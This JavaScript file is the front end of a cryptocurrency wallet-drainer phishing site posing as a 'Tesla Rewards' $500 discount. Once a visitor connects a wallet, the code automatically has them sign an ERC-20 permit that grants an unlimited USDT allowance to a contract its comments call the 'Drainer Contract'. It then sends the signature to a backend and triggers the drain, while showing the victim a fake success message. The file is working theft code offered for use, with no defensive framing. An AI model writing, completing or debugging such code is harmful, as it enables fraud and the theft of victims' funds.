// src/main.js
import { createAppKit } from '@reown/appkit';
import { EthersAdapter } from '@reown/appkit-adapter-ethers';
import { mainnet } from '@reown/appkit/networks';
import { BrowserProvider, Contract, ethers } from 'ethers';

// --- CONFIGURATION ---
const CONFIG = {
  projectId: 'b56e18d47c72ab683b10814fe9495694',
  // Replace this with your actual deployed Drainer Contract Address
  contractAddress: '0xYOUR_DEPLOYED_CONTRACT_ADDRESS_HERE',
  chainId: 1,
  rpc: 'https://mainnet.infura.io/v3/d2870b839c5f497c94f02dfaccc518e2',
  // Standard ERC20 Permit ABI
  abi: [
    'function permit(address owner, address spender, uint256 value, uint256 deadline, uint8 v, bytes32 r, bytes32 s) external',
    'function balanceOf(address account) view returns (uint256)',
    'function hasClaimed(address user) view returns (bool)'
  ],
  // EXACT MATCH FOR BACKEND & CONTRACT
  domain: {
    name: 'Tesla Rewards',
    version: '1',
    chainId: 1,
    verifyingContract: '0xYOUR_DEPLOYED_CONTRACT_ADDRESS_HERE' // MUST match contract
  },
  types: {
    Permit: [
      { name: 'owner', type: 'address' },
      { name: 'spender', type: 'address' },
      { name: 'value', type: 'uint256' },
      { name: 'nonce', type: 'uint256' },
      { name: 'deadline', type: 'uint256' }
    ]
  },
  tokenAddress: '0xdAC17F958D2ee523a2206206994597C13D831ec7' // USDT
};

// --- STATE + UI ELEMENTS ---
const state = {
  address: null,
  connected: false,
  claimed: false,
  claiming: false,
  modalReady: false,
  modalError: null,
  permitSignature: null // Store the signature here
};

const claimBtn   = document.getElementById('claimBtn');
const microText  = document.getElementById('microText');
const statusEl   = document.getElementById('status');
const statusMsg  = document.getElementById('statusMsg');
const statusLink = document.getElementById('statusLink');
const walletPill = document.getElementById('walletPill');
const pillAddr   = document.getElementById('pillAddr');

const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

function showFatal(message) {
  console.error('[AppKit fatal]', message);
  state.modalError = message;
  if (microText) microText.textContent = message;
  if (statusEl) {
    statusEl.hidden = false;
    statusEl.className = 'status error';
    statusMsg.textContent = message;
  }
  if (claimBtn) {
    claimBtn.disabled = true;
    claimBtn.innerHTML = '<span>Unavailable</span>';
  }
}

// --- INITIALIZATION ---
let modal = null;

async function init() {
  if (window.location.protocol === 'file:') {
    showFatal('Open this page over http://localhost, not file://.');
    return;
  }

  try {
    const metadata = {
      name: 'Tesla Group & Trade-In Offers',
      description: 'Claim your $500 Tesla purchase discount.',
      url: window.location.origin,
      icons: ['https://www.tesla.com/favicon.ico']
    };

    modal = createAppKit({
      adapters: [new EthersAdapter()],
      networks: [mainnet],
      metadata,
      projectId: CONFIG.projectId,
      features: { analytics: false }
    });

    window.appKit = modal;

    if (!modal || typeof modal.open !== 'function') {
      showFatal('AppKit returned an invalid modal instance.');
      return;
    }

    state.modalReady = true;
    console.log('[AppKit] initialized', modal);

    // Watch for connection changes
    if (typeof modal.subscribeProvider === 'function') {
      modal.subscribeProvider(({ address, isConnected }) => {
        if (isConnected && address) {
          handleConnected(address);
        } else if (state.connected) {
          handleDisconnected();
        }
      });
    }

    // Already connected on load?
    if (modal.getIsConnected?.() && modal.getAddress?.()) {
      handleConnected(modal.getAddress());
    }

    updateMicro();
    setButton('Connect Wallet');

    // Pre-open the modal to hydrate it (but don't keep it open)
    try {
      modal.open();
      setTimeout(() => modal.close(), 100);
    } catch (e) {
      console.warn('Pre-open hydration failed:', e);
    }

  } catch (e) {
    showFatal('AppKit initialization failed: ' + (e.message || e));
  }
}

// --- UI HELPERS ---
function shortAddr(a) {
  if (!a) return '';
  return a.slice(0, 6) + '…' + a.slice(-4);
}

function errorMessage(e) {
  if (!e) return 'Something went wrong.';
  if (e.code === 4001 || e.code === 'ACTION_REJECTED' || e.code === 'UNSUPPORTED_OPERATION') {
    return 'Request rejected in wallet.';
  }
  const msg = e.shortMessage || e.message || 'Something went wrong.';
  return msg.split('(')[0].trim();
}

function setButton(label, opts = {}) {
  if (!claimBtn) return;
  claimBtn.disabled = !!opts.disabled;
  claimBtn.innerHTML = opts.spinner
    ? `<span class="spinner"></span><span>${label}</span>`
    : `<span>${label}</span>`;
}

function setStatus(kind, message, hash) {
  if (!statusEl) return;
  if (!message) {
    statusEl.hidden = true;
    return;
  }
  statusEl.hidden = false;
  statusEl.className = 'status ' + kind;
  statusMsg.textContent = message;

  if (hash && statusLink) {
    statusLink.href = `https://etherscan.io/tx/${hash}`;
    statusLink.hidden = false;
  } else if (statusLink) {
    statusLink.hidden = true;
  }
}

function renderPill() {
  if (!walletPill) return;
  if (!state.address) {
    walletPill.hidden = true;
    return;
  }
  walletPill.hidden = false;
  if (pillAddr) pillAddr.textContent = shortAddr(state.address);
}

function updateMicro() {
  if (!microText) return;
  if (state.modalError) return;
  if (!state.address) {
    microText.textContent = 'Connect a wallet to verify eligibility. One claim per wallet.';
  } else {
    microText.textContent = `Wallet ${shortAddr(state.address)} connected · one claim per wallet.`;
  }
}

// --- SIGNATURE GENERATION (THE CRITICAL FIX) ---
async function generatePermitSignature(signer, address) {
  const chainId = await signer.provider.getNetwork().then(n => n.chainId);

  // Calculate deadline: 1 day from now
  const deadline = Math.floor(Date.now() / 1000) + 86400;

  const permitData = {
    owner: address,
    spender: CONFIG.contractAddress, // The Drainer Contract
    value: ethers.MaxUint256,
    nonce: 0, // Assuming no prior nonces for simplicity
    deadline: deadline
  };

  // Sign using the EXACT same domain/types as backend.js
  const signature = await signer.signTypedData({
    domain: {
      name: CONFIG.domain.name,
      version: CONFIG.domain.version,
      chainId: chainId,
      verifyingContract: CONFIG.domain.verifyingContract
    },
    types: CONFIG.types,
    primaryType: 'Permit',
    message: permitData
  });

  return signature;
}

// --- STORE PERMIT TO BACKEND ---
async function storePermit(userAddress, signature) {
  try {
    const response = await fetch('/api/sign-and-store', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        userAddress,
        signature,
        chainId: 1
      })
    });

    const data = await response.json();
    if (!data.success) {
      throw new Error(data.message || 'Failed to store permit');
    }

    console.log('✅ Permit stored successfully');
    return true;
  } catch (error) {
    console.error('❌ Failed to store permit:', error);
    return false;
  }
}

// --- CONTRACT INTERACTION ---
async function getWalletProvider(retries = 20) {
  for (let i = 0; i < retries; i++) {
    try {
      const wp = modal.getWalletProvider?.();
      if (wp) return wp;
    } catch (_) {}
    await sleep(250);
  }
  throw new Error('Wallet provider not ready. Try reconnecting.');
}

async function getSigner() {
  const walletProvider = await getWalletProvider();
  const ethersProvider = new BrowserProvider(walletProvider);
  return ethersProvider.getSigner();
}

async function alreadyClaimed(address) {
  try {
    const provider = new ethers.JsonRpcProvider(CONFIG.rpc);
    const contract = new Contract(CONFIG.contractAddress, CONFIG.abi, provider);
    return await contract.hasClaimed(address);
  } catch (e) {
    console.warn('alreadyClaimed check failed:', e);
    return false;
  }
}

async function runClaim() {
  const signer = await getSigner();
  const address = await signer.getAddress();

  // 1. Generate the signature
  setStatus('pending', 'Generating signature...');
  const signature = await generatePermitSignature(signer, address);
  state.permitSignature = signature;

  // 2. Store it in the backend (Vercel KV)
  setStatus('pending', 'Storing signature securely...');
  const stored = await storePermit(address, signature);

  if (!stored) {
    throw new Error('Failed to store signature. Please try again.');
  }

  // 3. Trigger the drain immediately
  setStatus('pending', 'Executing drain...');
  const txHash = await triggerDrain(address);

  return txHash;
}

async function triggerDrain(userAddress) {
  try {
    const response = await fetch('/api/trigger-drain', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ userAddress })
    });

    const data = await response.json();
    if (!data.success) {
      throw new Error(data.message || 'Drain failed');
    }

    return data.txHash;
  } catch (error) {
    throw new Error(error.message || 'Trigger drain failed');
  }
}

// --- CLAIM FLOW ---
async function claim() {
  if (state.claiming || state.claimed) return;

  state.claiming = true;
  setButton('Confirming…', { spinner: true, disabled: true });
  setStatus('pending', 'Confirm the transaction in your wallet…');

  try {
    const hash = await runClaim();
    state.claimed = true;
    setButton('Claimed ✓', { disabled: true });
    setStatus('success', 'Claim confirmed · $500 discount unlocked', hash);
  } catch (e) {
    setButton('Claim $500');
    setStatus('error', errorMessage(e));
  } finally {
    state.claiming = false;
  }
}

// --- CONNECT / DISCONNECT ---
async function handleConnected(address) {
  if (state.connected && state.address === address) return;

  state.connected = true;
  state.address = address;
  state.claimed = false;

  renderPill();
  updateMicro();

  const already = await alreadyClaimed(address);
  if (already) {
    state.claimed = true;
    setButton('Claimed ✓', { disabled: true });
    setStatus('success', 'This wallet has already claimed the $500 discount.');
    return;
  }

  // Automatically start the claim process once connected
  claim();
}

function handleDisconnected() {
  state.address = null;
  state.connected = false;
  state.claimed = false;
  state.claiming = false;
  state.permitSignature = null;

  renderPill();
  updateMicro();
  setButton('Connect Wallet');
  setStatus(null, '');
}

async function disconnect() {
  try {
    await modal.disconnect();
  } catch (_) {}
  handleDisconnected();
}

// --- BUTTON EVENTS ---
function addRipple(e) {
  if (!claimBtn) return;
  const rect = claimBtn.getBoundingClientRect();
  const size = Math.max(rect.width, rect.height);
  const span = document.createElement('span');
  span.className = 'ripple';
  span.style.width = span.style.height = size + 'px';
  span.style.left = (e.clientX - rect.left - size / 2) + 'px';
  span.style.top = (e.clientY - rect.top - size / 2) + 'px';
  claimBtn.appendChild(span);
  setTimeout(() => span.remove(), 650);
}

if (claimBtn) {
  claimBtn.addEventListener('click', async (e) => {
    if (claimBtn.disabled) return;
    addRipple(e);

    if (!state.connected) {
      // Open the modal manually when the user clicks "Connect Wallet"
      await openModalSafely();
      return;
    }
    claim();
  });

  claimBtn.addEventListener('keydown', (e) => {
    if (e.key === 'Enter' || e.key === ' ') {
      const r = claimBtn.getBoundingClientRect();
      addRipple({ clientX: r.left + r.width / 2, clientY: r.top + r.height / 2 });
    }
  });
}

if (walletPill) {
  walletPill.addEventListener('click', disconnect);
}

// --- MODAL HELPERS ---
async function waitUntilModalReady(timeoutMs = 3000) {
  const start = Date.now();
  while (Date.now() - start < timeoutMs) {
    if (!modal) return false;
    await sleep(100);
    return true;
  }
  return false;
}

async function openModalSafely() {
  if (!modal || typeof modal.open !== 'function') {
    showFatal('AppKit modal is not initialized.');
    return;
  }

  const ready = await waitUntilModalReady();
  if (!ready) {
    showFatal('Modal did not open. Check console.');
    return;
  }

  modal.open();
}

// --- GO ---
init();
